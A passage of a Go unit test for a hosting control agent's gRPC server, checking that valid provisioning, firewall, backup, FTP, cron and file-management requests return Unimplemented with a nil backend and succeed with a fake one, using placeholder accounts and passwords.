				_, err := nilSrv.TerminateHostingUser(ctx, &agentv1.TerminateHostingUserRequest{
					AccountId:        "acct_1",
					Username:         "alice",
					Uid:              2001,
					ResellerUsername: "acmehost",
					Domains:          []string{"alice.example.com"},
					RemoveHomeDir:    true,
					DropValkeyAcl:    true,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.TerminateHostingUser(ctx, &agentv1.TerminateHostingUserRequest{
					AccountId:        "acct_1",
					Username:         "alice",
					Uid:              2001,
					ResellerUsername: "acmehost",
					Domains:          []string{"alice.example.com"},
				})
				if err != nil {
					return err
				}
				if !resp.GetTerminated() {
					t.Fatalf("unexpected TerminateHostingUser response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ApplyHostingDomainVhost",
			callNil: func() error {
				_, err := nilSrv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_PHP,
					RuntimeVersion: "8.3",
					SocketPath:     "/run/hoist-users/alice/php-8.3.sock",
					Redirects: []*agentv1.HostingDomainRedirect{
						{SourcePath: "/old", TargetUrl: "https://alice.example.com/new", StatusCode: 301, Enabled: true},
					},
					SecurityRules: []*agentv1.HostingDomainSecurityRule{
						{Kind: "ip_deny", PathPrefix: "/admin", Value: "203.0.113.0/24", Enabled: true},
					},
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ApplyHostingDomainVhost(ctx, &agentv1.ApplyHostingDomainVhostRequest{
					AccountId:      "acct_1",
					DomainId:       "dom_1",
					Username:       "alice",
					Uid:            2001,
					Domain:         "alice.example.com",
					Kind:           agentv1.HostingDomainKind_HOSTING_DOMAIN_KIND_PRIMARY,
					DocrootRelpath: "public_html",
					RuntimeType:    agentv1.HostingRuntimeType_HOSTING_RUNTIME_TYPE_PHP,
					RuntimeVersion: "8.3",
					SocketPath:     "/run/hoist-users/alice/php-8.3.sock",
				})
				if err != nil {
					return err
				}
				if !resp.GetApplied() {
					t.Fatalf("unexpected ApplyHostingDomainVhost response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ProvisionUserDatabase",
			callNil: func() error {
				_, err := nilSrv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:      "acct_1",
					Username:       "alice",
					Engine:         agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName:   "alice_wp",
					DbUsername:     "alice_wpuser",
					DbPassword:     "StrongPass1234!",
					MaxConnections: 25,
					Privileges:     []string{"ALL"},
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:      "acct_1",
					Username:       "alice",
					Engine:         agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName:   "alice_wp",
					DbUsername:     "alice_wpuser",
					DbPassword:     "StrongPass1234!",
					MaxConnections: 25,
					Privileges:     []string{"ALL"},
				})
				if err != nil {
					return err
				}
				if !resp.GetCreated() || resp.GetDatabaseName() != "alice_wp" {
					t.Fatalf("unexpected ProvisionUserDatabase response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ProvisionValkeyACL",
			callNil: func() error {
				_, err := nilSrv.ProvisionValkeyACL(ctx, &agentv1.ProvisionValkeyACLRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Password:  "ValkeySecretPassword123",
					KeyPrefix: "alice:",
					Enabled:   true,
					Port:      6379,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ProvisionValkeyACL(ctx, &agentv1.ProvisionValkeyACLRequest{
					AccountId: "acct_1",
					Username:  "alice",
					Password:  "ValkeySecretPassword123",
					KeyPrefix: "alice:",
					Enabled:   true,
					Port:      6379,
				})
				if err != nil {
					return err
				}
				if !resp.GetAclSaved() || resp.GetKeyPrefix() != "alice:" {
					t.Fatalf("unexpected ProvisionValkeyACL response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "SyncLoopbackFirewall",
			callNil: func() error {
				_, err := nilSrv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					UidRangeMin:              2000,
					UidRangeMax:              60000,
					BlockedControlPlanePorts: []int32{8080, 16379, 16380},
					AllowedSharedServicePorts: []int32{5432, 3306, 6379},
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 10421, DomainId: "dom_1"},
					},
					BlockCloudMetadata: true,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.SyncLoopbackFirewall(ctx, &agentv1.SyncLoopbackFirewallRequest{
					UidRangeMin: 2000,
					UidRangeMax: 60000,
					PortBindings: []*agentv1.LoopbackPortBinding{
						{Uid: 2001, Username: "alice", Port: 10421, DomainId: "dom_1"},
					},
					BlockCloudMetadata: true,
				})
				if err != nil {
					return err
				}
				if !resp.GetApplied() || resp.GetTableName() != "inet hoist_user_isolation" {
					t.Fatalf("unexpected SyncLoopbackFirewall response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "MeasureHostingUsage",
			callNil: func() error {
				_, err := nilSrv.MeasureHostingUsage(ctx, &agentv1.MeasureHostingUsageRequest{
					AccountId:      "acct_1",
					Username:       "alice",
					BandwidthMonth: "2027-01",
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.MeasureHostingUsage(ctx, &agentv1.MeasureHostingUsageRequest{
					AccountId:      "acct_1",
					Username:       "alice",
					BandwidthMonth: "2027-01",
				})
				if err != nil {
					return err
				}
				if len(resp.GetReports()) != 1 {
					t.Fatalf("unexpected MeasureHostingUsage response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "RunAccountBackup",
			callNil: func() error {
				_, err := nilSrv.RunAccountBackup(ctx, &agentv1.RunAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					LocalDestPath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
					Databases: []*agentv1.BackupDatabaseSpec{
						{
							Engine:       agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
							DatabaseName: "alice_wp",
							Username:     "alice_wpuser",
						},
					},
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.RunAccountBackup(ctx, &agentv1.RunAccountBackupRequest{
					AccountId:     "acct_1",
					BackupId:      "bkp_1",
					Username:      "alice",
					Uid:           2001,
					Kind:          agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					LocalDestPath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey: validBackupKey32(),
					AadMetadata:   &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
				})
				if err != nil {
					return err
				}
				if !resp.GetEncrypted() || resp.GetAadUsed() != "account:acct_1:alice" {
					t.Fatalf("unexpected RunAccountBackup response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "RestoreAccountBackup",
			callNil: func() error {
				_, err := nilSrv.RestoreAccountBackup(ctx, &agentv1.RestoreAccountBackupRequest{
					AccountId:      "acct_1",
					BackupId:       "bkp_1",
					Username:       "alice",
					Uid:            2001,
					Gid:            2001,
					Kind:           agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					StoragePath:    "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey:  validBackupKey32(),
					AadMetadata:    &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
					ExpectedSha256: validSHA256,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.RestoreAccountBackup(ctx, &agentv1.RestoreAccountBackupRequest{
					AccountId:      "acct_1",
					BackupId:       "bkp_1",
					Username:       "alice",
					Uid:            2001,
					Gid:            2001,
					Kind:           agentv1.HostingBackupKind_HOSTING_BACKUP_KIND_FULL,
					StoragePath:    "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
					EncryptionKey:  validBackupKey32(),
					AadMetadata:    &agentv1.HostingBackupAAD{AccountId: "acct_1", Username: "alice"},
					ExpectedSha256: validSHA256,
				})
				if err != nil {
					return err
				}
				if !resp.GetRestored() {
					t.Fatalf("unexpected RestoreAccountBackup response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ProvisionUserDatabaseDropUser",
			callNil: func() error {
				_, err := nilSrv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:  "acct_1",
					Username:   "alice",
					Engine:     agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DbUsername: "alice_wpuser",
					DropUser:   true,
				})
				return err
			},
			callWired: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:  "acct_1",
					Username:   "alice",
					Engine:     agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DbUsername: "alice_wpuser",
					DropUser:   true,
				})
				return err
			},
		},
		{
			name: "ProvisionUserDatabaseRevokePrivileges",
			callNil: func() error {
				_, err := nilSrv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:        "acct_1",
					Username:         "alice",
					Engine:           agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName:     "alice_wp",
					DbUsername:       "alice_wpuser",
					RevokePrivileges: true,
				})
				return err
			},
			callWired: func() error {
				_, err := srv.ProvisionUserDatabase(ctx, &agentv1.ProvisionUserDatabaseRequest{
					AccountId:        "acct_1",
					Username:         "alice",
					Engine:           agentv1.DatabaseEngine_DATABASE_ENGINE_POSTGRESQL,
					DatabaseName:     "alice_wp",
					DbUsername:       "alice_wpuser",
					RevokePrivileges: true,
				})
				return err
			},
		},
		{
			name: "ManageHostingFTPAccount",
			callNil: func() error {
				_, err := nilSrv.ManageHostingFTPAccount(ctx, &agentv1.ManageHostingFTPAccountRequest{
					Username:     "alice",
					Uid:          2001,
					Gid:          2001,
					Login:        "deploy@alice.example.com",
					HomeRelpath:  "public_html",
					PasswordHash: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy",
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ManageHostingFTPAccount(ctx, &agentv1.ManageHostingFTPAccountRequest{
					Username:     "alice",
					Uid:          2001,
					Gid:          2001,
					Login:        "deploy@alice.example.com",
					HomeRelpath:  "public_html",
					PasswordHash: "$2a$10$N9qo8uLOickgx2ZMRZoMyeIjZAgcfl7p92ldGxad68LJZdL17lhWy",
				})
				if err != nil {
					return err
				}
				if !resp.GetApplied() || resp.GetLogin() != "deploy@alice.example.com" {
					t.Fatalf("unexpected ManageHostingFTPAccount response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ManageHostingCronJob",
			callNil: func() error {
				_, err := nilSrv.ManageHostingCronJob(ctx, &agentv1.ManageHostingCronJobRequest{
					Username:    "alice",
					Uid:         2001,
					Gid:         2001,
					JobId:       "job_1",
					Name:        "nightly",
					Schedule:    "0 2 * * *",
					CommandArgv: []string{"/usr/bin/php", "/home/alice/public_html/cron.php"},
					Enabled:     true,
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ManageHostingCronJob(ctx, &agentv1.ManageHostingCronJobRequest{
					Username:    "alice",
					Uid:         2001,
					Gid:         2001,
					JobId:       "job_1",
					Name:        "nightly",
					Schedule:    "0 2 * * *",
					CommandArgv: []string{"/usr/bin/php", "/home/alice/public_html/cron.php"},
					Enabled:     true,
				})
				if err != nil {
					return err
				}
				if !resp.GetApplied() || resp.GetTimerUnitName() != "hoist-ucron-alice-job_1.timer" {
					t.Fatalf("unexpected ManageHostingCronJob response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "ManageHostingFiles",
			callNil: func() error {
				_, err := nilSrv.ManageHostingFiles(ctx, &agentv1.ManageHostingFilesRequest{
					Op:       agentv1.HostingFileOp_HOSTING_FILE_OP_LIST_DIR,
					Username: "alice",
					Uid:      2001,
					Gid:      2001,
					RelPath:  "public_html",
				})
				return err
			},
			callWired: func() error {
				resp, err := srv.ManageHostingFiles(ctx, &agentv1.ManageHostingFilesRequest{
					Op:       agentv1.HostingFileOp_HOSTING_FILE_OP_LIST_DIR,
					Username: "alice",
					Uid:      2001,
					Gid:      2001,
					RelPath:  "public_html",
				})
				if err != nil {
					return err
				}
				if len(resp.GetEntries()) != 1 {
					t.Fatalf("unexpected ManageHostingFiles response: %+v", resp)
				}
				return nil
			},
		},
		{
			name: "StreamAccountBackup",
			callNil: func() error {
				return nilSrv.StreamAccountBackup(&agentv1.StreamAccountBackupRequest{
					Username:    "alice",
					StoragePath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
				}, &fakeBackupStreamServer{ctx: ctx})
			},
			callWired: func() error {
				st := &fakeBackupStreamServer{ctx: ctx}
				if err := srv.StreamAccountBackup(&agentv1.StreamAccountBackupRequest{
					Username:    "alice",
					StoragePath: "/var/lib/hosting-panel/account-backups/alice/bkp_1.tar.gz.enc",
				}, st); err != nil {
					return err
				}
				if len(st.chunks) != 1 || string(st.chunks[0].GetData()) != "ciphertext" {
					t.Fatalf("unexpected StreamAccountBackup chunks: %+v", st.chunks)
				}
				return nil
			},
		},
	}

	for _, vc := range validCalls {
		t.Run("nil_backend_"+vc.name, func(t *testing.T) {
			err := vc.callNil()
			if status.Code(err) != codes.Unimplemented {
				t.Fatalf("expected codes.Unimplemented when Hosting is nil for %s, got %v (%v)", vc.name, status.Code(err), err)
			}
		})
		t.Run("wired_backend_"+vc.name, func(t *testing.T) {
			if err := vc.callWired(); err != nil {
				t.Fatalf("expected nil error for valid %s call, got %v", vc.name, err)
			}
		})
	}
	if calls := hostingFake.calls.Load(); calls != int64(len(validCalls)) {
		t.Fatalf("expected %d HostingOps backend invocations for valid requests, got %d", len(validCalls), calls)
	}
}
